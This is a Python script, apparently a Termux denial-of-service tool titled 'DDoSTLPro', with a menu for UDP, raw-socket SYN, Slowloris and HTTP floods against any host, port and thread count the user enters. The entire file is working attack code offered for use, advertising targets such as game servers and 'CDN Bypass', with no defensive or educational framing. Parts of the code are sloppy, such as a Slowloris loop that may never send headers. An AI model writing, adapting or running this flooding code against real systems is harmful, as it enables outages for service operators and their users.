#!/usr/bin/env python3
import socket, threading, random, time, os, sys, requests
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
import signal

class DDoSTLPro:
    def __init__(self):
        self.target = self.port = self.threads = self.method = ""
        self.running = False
        self.packets = self.bytes_sent = 0
    
    def clear(self): 
        os.system('clear')
    
    def banner(self):
        self.clear()
        print('''\033[91m
██████╗██╗  ██╗███████╗ █████╗ ██████╗  ██████╗██╗  ██╗
██╔══██╗██║ ██╔╝██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝
██████╔╝█████╔╝ █████╗  ███████║██████╔╝██║     █████╔╝ 
██╔══██╗██╔═██╗ ██╔══╝  ██╔══██║██╔══██╗██║     ██╔═██╗ 
██║  ██║██║  ██║███████╗██║  ██║██║  ██║╚██████╗██║  ██╗
╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝\033[0m
\033[93m                       Termux Edition v4.0\033[0m''')
    
    def stats(self):
        while self.running:
            print(f"\r\033[92m📊 Packets: {self.packets:,} | MB: {self.bytes_sent/1e6:.1f} | Active: {self.threads}\033[0m", end='')
            time.sleep(1)
    
    def stop(self, signum, frame):
        self.running = False
        print(f"\n\n✅ Attack Stopped | Packets: {self.packets:,} | MB: {self.bytes_sent/1e6:.1f}")
        sys.exit(0)
    
    def udp(self):
        def worker():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            data = random._urandom(65507)
            while self.running:
                self.packets += 1
                self.bytes_sent += len(data)
                s.sendto(data, (self.target, self.port))
        self.attack(worker)
    
    def syn(self):
        def worker():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                while self.running:
                    ip = b'\x45\x00\x00\x28\xde\xad\xbe\xef\x00\x00\x40\x06\x00\x00'
                    ip += socket.inet_aton(self.target)
                    tcp = b'\xaa\xbb\x00\x50\x00\x00\x00\x00\x00\x00\x00\x00\x50\x02\x20\x00'
                    pkt = ip + tcp
                    self.packets += 1
                    self.bytes_sent += len(pkt)
                    s.sendto(pkt, (self.target, 0))
            except:
                self.udp()
        self.attack(worker)
    
    def slow(self):
        def worker():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.target, self.port))
            s.send(b"GET / HTTP/1.1\r\nHost: " + self.target.encode() + b"\r\n")
            i = random.randint(1, 5000)
            while self.running and i < 1000:
                s.send(f"X-{i}: {random.randint(1,5000)}\r\n".encode())
                i += 1
                time.sleep(9)
        self.attack(worker)
    
    def http(self):
        def worker():
            import urllib.request
            url = f"http://{self.target}:{self.port}/"
            while self.running:
                try:
                    req = urllib.request.Request(url, headers={
                        'User-Agent': 'Mozilla/5.0 (Android)',
                        'Cache-Control': 'no-cache'
                    })
                    resp = urllib.request.urlopen(req, timeout=5)
                    self.packets += 1
                    self.bytes_sent += len(resp.read())
                except: pass
        self.attack(worker)
    
    def attack(self, worker):
        signal.signal(signal.SIGINT, self.stop)
        self.running = True
        print(f"\n🚀 \033[91m{self.method.upper()} ATTACK LAUNCHED!\033[0m")
        threading.Thread(target=self.stats, daemon=True).start()
        
        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            for _ in range(self.threads):
                ex.submit(worker)
        
        try:
            while self.running: time.sleep(1)
        except KeyboardInterrupt:
            self.stop(0,0)
    
    def main_menu(self):
        print("\n\033[92m" + "="*50 + "\033[0m")
        print(" \033[93m[1]\033[91m UDP FLOOD    \033[0m(Game Servers)")
        print(" \033[93m[2]\033[91m SYN FLOOD    \033[0m(Windows/Linux)")
        print(" \033[93m[3]\033[91m SLOWLORIS    \033[0m(Web Stealth)")
        print(" \033[93m[4]\033[91m HTTP FLOOD   \033[0m(CDN Bypass)")
        print(" \033[93m[0]\033[0m EXIT")
        print("\033[92m" + "="*50 + "\033[0m")
    
    def run(self):
        while True:
            self.banner()
            self.main_menu()
            choice = input("\n\033[96m⚔️  Method: \033[0m").strip()
            
            if choice == '0': sys.exit()
            if choice not in ['1','2','3','4']:
                input("\033[91mInvalid! Press Enter...\033[0m")
                continue
            
            self.banner()
            self.target = input("\033[93m🎯 Target: \033[0m").strip()
            if not self.target: continue
            
            try:
                self.target = socket.gethostbyname(self.target)
            except:
                print("\033[91mInvalid target!\033[0m")
                input("Press Enter...")
                continue
            
            self.port = int(input("\033[93m🔌 Port [80]: \033[0m") or 80)
            self.threads = int(input("\033[93m💥 Threads [500]: \033[0m") or 500)
            
            methods = {'1':'udp', '2':'syn', '3':'slow', '4':'http'}
            self.method = methods[choice]
            
            print(f"\n🎯 {self.target}:{self.port} | {self.method.upper()} | {self.threads}t")
            input("\033[92mPress Enter to ATTACK...\033[0m")
            getattr(self, self.method)()

if __name__ == "__main__":
    DDoSTLPro().run()
